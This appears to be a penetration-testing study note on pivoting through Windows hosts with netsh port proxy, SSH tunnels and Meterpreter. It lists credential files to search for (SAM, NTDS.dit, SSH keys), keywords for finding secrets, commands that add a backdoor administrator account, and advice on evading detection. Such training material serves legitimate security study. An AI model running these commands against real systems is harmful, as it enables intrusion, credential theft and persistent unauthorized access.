```markdown
---
tags:
  - cpts
  - penetration-testing
  - windows-netsh-port-forwarding
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Windows Netsh Port Forwarding

> **🎯 Objective:** Understand and implement native Windows port forwarding using netsh.exe for pivoting.

---

## 📋 Overview

Windows Netsh is a built-in command-line utility used to configure network settings, including IPv4-to-IPv4 port proxy forwarding. This technique allows an attacker to pivot through a compromised host without needing external tools.

**Key Concepts:**
- Network Shell (netsh.exe)
- Port Proxy Forwarding
- Living off the Land

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
ipconfig /all
netstat -an | findstr :3389
```

### Service-Specific Enumeration
```bash
netsh interface portproxy show v4tov4
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Misconfigured firewall rules | Allows unauthorized access | High |
| Weak credentials on pivot host | Easy to exploit | Medium |
| Unrestricted port forwarding | Exposes internal services | High |

### Misconfiguration Checklist
- [ ] Firewall rules allow unrestricted traffic
- [ ] Default credentials used on pivot host
- [ ] Port forwarding rules expose sensitive ports

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Netsh Port Forwarding
```bash
netsh.exe interface portproxy add v4tov4 listenport=8080 listenaddress=10.129.15.150 connectport=3389 connectaddress=172.16.5.25
```

### Attack Vector 2: SSH Tunneling with Netsh Forward
```bash
ssh -L 9999:172.16.5.19:3389 user@10.129.15.150 -p 8080
```

### Attack Vector 3: Meterpreter Port Forwarding
```ruby
meterpreter > portfwd add -l 8081 -p 3389 -r 172.16.5.19
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
netsh.exe interface portproxy delete v4tov4 listenport=8080 listenaddress=10.129.15.150
whoami /priv
```

### Persistence & Lateral Movement
```bash
net user hacker Passw0rd! /add
net localgroup administrators hacker /add
```

---

## 🗺️ Exam Mental Model

```text
Windows Netsh Port Forwarding
├── Introduction to Netsh
│   ├── What is Netsh?
│   └── Netsh Capabilities
├── Basic Netsh Port Forwarding
│   ├── IPv4-to-IPv4 Port Proxy
│   │   ├── Creating Port Forward Rule
│   │   └── Verifying Port Forward
│   └── Understanding the Configuration
└── Practical Implementation
    ├── Step 1: Access Windows Pivot Host
    ├── Step 2: Create Port Forward Rule
    ├── Step 3: Verify Configuration
    └── Step 4: Test Port Forward
```

> [!SUCCESS] Netsh Rule of Thumb
> Use netsh for native port forwarding when no external tools are available.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Misconfigured firewall rules | Monitor event logs for changes | Implement strict access controls |
| Weak credentials on pivot host | Conduct regular password audits | Enforce strong password policies |
| Unrestricted port forwarding | Use network monitoring tools | Limit exposed ports and services |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Netsh.exe is a built-in Windows utility for configuring network settings.
> 2. Port proxy rules created with netsh are persistent across reboots.
> 3. Use non-standard ports to avoid detection.

---

## 🔗 Related Topics

- [[Windows Firewall Configuration]]
- [[SSH Tunneling Techniques]]
- [[Meterpreter Usage]]

---

## 🧪 Practice

- [ ] HTB Room: Pivoting
- [ ] CTF Challenge: Port Forwarding
- [ ] Reproduce exploit manually without tools
```